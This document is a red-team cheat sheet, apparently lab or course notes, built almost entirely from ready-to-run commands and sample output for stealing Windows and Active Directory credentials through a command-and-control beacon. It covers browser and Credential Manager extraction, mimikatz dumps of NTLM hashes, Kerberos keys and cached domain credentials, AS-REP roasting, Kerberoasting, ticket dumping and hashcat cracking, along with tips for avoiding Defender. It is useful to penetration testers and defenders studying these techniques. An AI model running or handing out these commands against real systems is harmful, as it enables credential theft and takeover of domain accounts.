## 🗝️  **CREDENTIAL EXTRACTION FROM WEB BROWSERS**

- Requires Medium Integrity Beacon

```powershell
beacon> execute-assembly C:\Tools\SharpDPAPI\SharpChrome\bin\Release\SharpChrome.exe logins
```


## 🛡️ **CREDENTIAL EXTRACTION: WINDOWS CREDENTIAL MANAGER**

-  Requires a Medium Integrity Beacon and access to the user account whose credentials you want to extract.
  
>Enumerate if there are saved credentials
```powershell
beacon> run vaultcmd /listcreds:"Windows Credentials" /all
```

>Decrypt with SharpDPAPI*
```powershell
beacon> execute-assembly C:\Tools\SharpDPAPI\SharpDPAPI\bin\Release\SharpDPAPI.exe credentials /rpc
```


## 🧠 **EXTRACT CREDS FROM THE OS**

> Extract the **NTLM** hash -> Pass The Hash
> You must have a high integrity beacon and **then use ! to impersonate the SYSTEM token**

```powershell
beacon> mimikatz sekurlsa::logonpasswords
```

 ```powershell
 PS C:\Tools\hashcat> .\hashcat.exe -a 0 -m 1000 .\ntlm.hash .\example.dict -r .\rules\dive.rule
```


> Extract AES256 Kerberos KEY -> the longest des_cbc_md4.

```powershell
beacon> mimikatz sekurlsa::ekeys
```

```powershell
PS C:\Tools\hashcat> .\hashcat.exe -a 0 -m 28900 .\sha256.hash .\example.dict -r .\rules\dive.rule
```

## 📦 **CREDENTIALS STORED IN DOMAIN CACHE**

```powershell
beacon> mimikatz !lsadump::cache
```

```powershell
PS C:\Tools\hashcat> .\hashcat.exe -a 0 -m 2100 .\mscachev2.hash .\example.dict -r .\rules\dive.rule
```

## 🔥 **KERBEROS TICKETS**


> SAFER APPROACH
**AS-REP Roasting** / **Kerberoasting** A safer approach is to use an enumeration tool to triage potential targets first, then roast them more selectively.

```powershell
beacon> execute-assembly C:\Tools\ADSearch\ADSearch\bin\Release\ADSearch.exe -s "(&(samAccountType=805306368)(servicePrincipalName=*)(!samAccountName=krbtgt)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))" --attributes cn,samaccountname,serviceprincipalname
            
[...]
[*] TOTAL NUMBER OF SEARCH RESULTS: 1
	[+] cn                   : MSSQL Service
	[+] samaccountname       : mssql_svc
[...]

> THESE COMMANDS WILL GET THE SPN ACCOUNT NOT THE AD USER
CHANGE /spn TO /user and just put the username

beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asreproast /spn:MSSQLSvc/lon-sql-1.contoso.com:1433 /format:hashcat /nowrap

beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe kerberoast /spn:MSSQLSvc/lon-sql-1.contoso.com:1433 /format:hashcat /simple /nowrap
```

**AS-REP Roasting**

>Search for accounts

```powershell
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asreproast /format:hashcat /nowrap
```

```powershell
PS C:\Tools\hashcat> .\hashcat.exe -a 0 -m 18200 .\asrep.hash .\example.dict -r .\rules\dive.rule
```

**Kerberoasting**

> Search for accounts

```powershell
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe kerberoast /format:hashcat /simple
```

```powershell
PS C:\Tools\hashcat> .\hashcat.exe -a 0 -m 13100 .\kerb.hash .\example.dict -r .\rules\dive.rule
```


**List Tickets**

>Must have High Integrity*

> Using BOF

```
beacon> krb_triage
[+] Kerbeus TRIAGE by RalfHacker

Action: List Kerberos Tickets (All Users)

--------------------------------------------------------------------------------------------------------------------------
| LUID        | Client                                   | Service                                  |            End Time |
--------------------------------------------------------------------------------------------------------------------------
| 0:0x2c2e64  | rsteel @ DOMAIN NAME                     | krbtgt/DOMAIN NAME                     | 31.01.2026 02:37:03 |
--------------------------------------------------------------------------------------------------------------------------
```
**Dump Tickets**
```
beacon> krb_dump /user:rsteel /service:krbtgt
[+] Kerbeus DUMP by RalfHacker

Action: List Kerberos Tickets for 'rsteel'

[*] Target service  : krbtgt
[*] Target user     : rsteel

UserName                : rsteel
Domain                  : DOMAIN NAME
LogonId                 : 0:0x2c25f4
Session                 : 0
UserSID                 : S-1-5-21-3926355307-1661546229-813047887-1108
Authentication package  : Negotiate
LogonServer             : LON-DC-1
UserPrincipalName       : rsteel@DOMAIN NAME

[...]

```

> Using Rubeus
>DEFENDER CATCHES THESE ONES

```powershell
beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe triage


beacon> execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe dump /luid:0x35b1d /service:krbtgt /nowrap
```
